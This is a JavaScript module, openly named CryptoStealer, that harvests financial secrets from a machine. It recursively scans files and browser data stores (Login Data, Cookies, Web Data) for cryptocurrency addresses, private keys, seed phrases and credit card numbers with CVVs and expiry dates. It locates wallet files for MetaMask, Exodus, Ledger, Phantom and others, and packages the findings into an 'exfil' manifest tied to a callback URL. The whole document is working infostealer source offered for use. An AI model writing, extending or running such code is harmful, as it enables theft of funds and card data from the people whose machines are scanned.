const fs = require('fs');
const path = require('path');
const crypto = require('crypto');
const { execSync } = require('child_process');

class CryptoStealer {
  constructor(outputDir = './output/crypto') {
    this.outputDir = outputDir;
    if (!fs.existsSync(outputDir)) fs.mkdirSync(outputDir, { recursive: true });
    
    this.walletPatterns = {
      btc: /\b[13][a-km-zA-HJ-NP-Z1-9]{25,34}\b|\bbc1[a-z0-9]{39,59}\b/g,
      eth: /\b0x[a-fA-F0-9]{40}\b/g,
      sol: /\b[1-9A-HJ-NP-Za-km-z]{32,44}\b/g,
      xmr: /\b4[0-9AB][1-9A-HJ-NP-Za-km-z]{93}\b/g,
      ltc: /\b[L3M][a-km-zA-HJ-NP-Z1-9]{25,34}\b/g,
      doge: /\bD[5-9A-HJ-NP-U][1-9A-HJ-NP-Za-km-z]{32}\b/g,
      privateKey: /\b[0-9a-fA-F]{64}\b/g,
      mnemonic: /\b([a-z]+\s+){11,23}[a-z]+\b/gi,
      seedPhrase: /(?:seed.?phrase|recovery.?phrase|mnemonic)[\s:=]+["']?([a-z\s]+)/gi
    };
    
    this.cardPatterns = {
      visa: /\b4[0-9]{12}(?:[0-9]{3})?\b/g,
      mastercard: /\b5[1-5][0-9]{14}\b/g,
      amex: /\b3[47][0-9]{13}\b/g,
      cvv: /\b\d{3,4}\b/g,
      expiry: /\b(0[1-9]|1[0-2])\s*[\/\-]\s*(2[0-9])\b/g
    };
  }

  scanText(text) {
    const results = { wallets: {}, cards: {}, credentials: {} };
    for (const [name, regex] of Object.entries(this.walletPatterns)) {
      const matches = [...text.matchAll(regex)].map(m => m[0] || m[1]).filter(Boolean);
      if (matches.length > 0) results.wallets[name] = [...new Set(matches)];
    }
    for (const [name, regex] of Object.entries(this.cardPatterns)) {
      const matches = [...text.matchAll(regex)].map(m => m[0]).filter(Boolean);
      if (matches.length > 0) results.cards[name] = [...new Set(matches)];
    }
    return results;
  }

  scanFile(filePath) {
    if (!fs.existsSync(filePath)) return null;
    const data = fs.readFileSync(filePath, 'utf8');
    const results = this.scanText(data);
    results.file = filePath;
    results.size = fs.statSync(filePath).size;
    results.entropy = this._entropy(data);
    return results;
  }

  scanDirectory(dirPath, exts = ['.txt','.json','.csv','.sql','.db','.log','.xml','.html','.js','.py','.ps1']) {
    const all = [];
    if (!fs.existsSync(dirPath)) return all;
    const files = this._walk(dirPath);
    for (const f of files) {
      if (exts.some(e => f.endsWith(e))) {
        try {
          const res = this.scanFile(f);
          if (res && (Object.keys(res.wallets).length > 0 || Object.keys(res.cards).length > 0)) {
            all.push(res);
          }
        } catch(e) {}
      }
    }
    return all;
  }

  extractWalletsFromBrowserData(browserDir) {
    const results = [];
    const targets = ['Login Data','Cookies','History','Web Data'];
    const files = this._walk(browserDir);
    for (const f of files) {
      const base = path.basename(f);
      if (targets.includes(base)) {
        try {
          const data = fs.readFileSync(f, 'utf8');
          const scan = this.scanText(data);
          if (Object.keys(scan.wallets).length > 0 || Object.keys(scan.cards).length > 0) {
            results.push({ file: f, type: base, ...scan });
          }
        } catch(e) {}
      }
    }
    return results;
  }

  extractCryptoWallets(dataDir) {
    const wallets = [];
    const targets = [
      'keystore','wallets','metamask','exodus','atomic','coinomi',
      'myetherwallet','ledger','trezor','phantom','solflare','trust wallet','binance'
    ];
    const files = this._walk(dataDir);
    for (const f of files) {
      const lower = f.toLowerCase();
      if (targets.some(t => lower.includes(t))) {
        wallets.push({ file: f, size: fs.statSync(f).size, mtime: fs.statSync(f).mtime });
      }
    }
    return wallets;
  }

  generateExfilPackage(findings, callbackURL) {
    const pkgId = 'crypto_' + Date.now();
    const pkgDir = path.join(this.outputDir, pkgId);
    fs.mkdirSync(pkgDir, { recursive: true });
    
    const manifest = {
      id: pkgId,
      created: new Date().toISOString(),
      callback: callbackURL,
      findings,
      summary: {
        totalFiles: findings.length,
        walletTypes: {},
        cardTypes: {},
        totalWallets: 0,
        totalCards: 0
      }
    };
    
    for (const f of findings) {
      for (const cat of Object.keys(f.wallets || {})) {
        manifest.summary.walletTypes[cat] = (manifest.summary.walletTypes[cat] || 0) + f.wallets[cat].length;
        manifest.summary.totalWallets += f.wallets[cat].length;
      }
      for (const cat of Object.keys(f.cards || {})) {
        manifest.summary.cardTypes[cat] = (manifest.summary.cardTypes[cat] || 0) + f.cards[cat].length;
        manifest.summary.totalCards += f.cards[cat].length;
      }
    }
    
    fs.writeFileSync(path.join(pkgDir, 'manifest.json'), JSON.stringify(manifest, null, 2));
    return { pkgId, dir: pkgDir, manifest };
  }

  _walk(dir) {
    let results = [];
    const list = fs.readdirSync(dir);
    for (const f of list) {
      const fp = path.join(dir, f);
      const stat = fs.statSync(fp);
      if (stat.isDirectory()) {
        try { results = results.concat(this._walk(fp)); } catch(e) {}
      } else {
        results.push(fp);
      }
    }
    return results;
  }

  _entropy(str) {
    const len = str.length;
    const freq = {};
    for (const c of str) freq[c] = (freq[c] || 0) + 1;
    let e = 0;
    for (const k in freq) {
      const p = freq[k] / len;
      e -= p * Math.log2(p);
    }
    return e;
  }
}

module.exports = CryptoStealer;

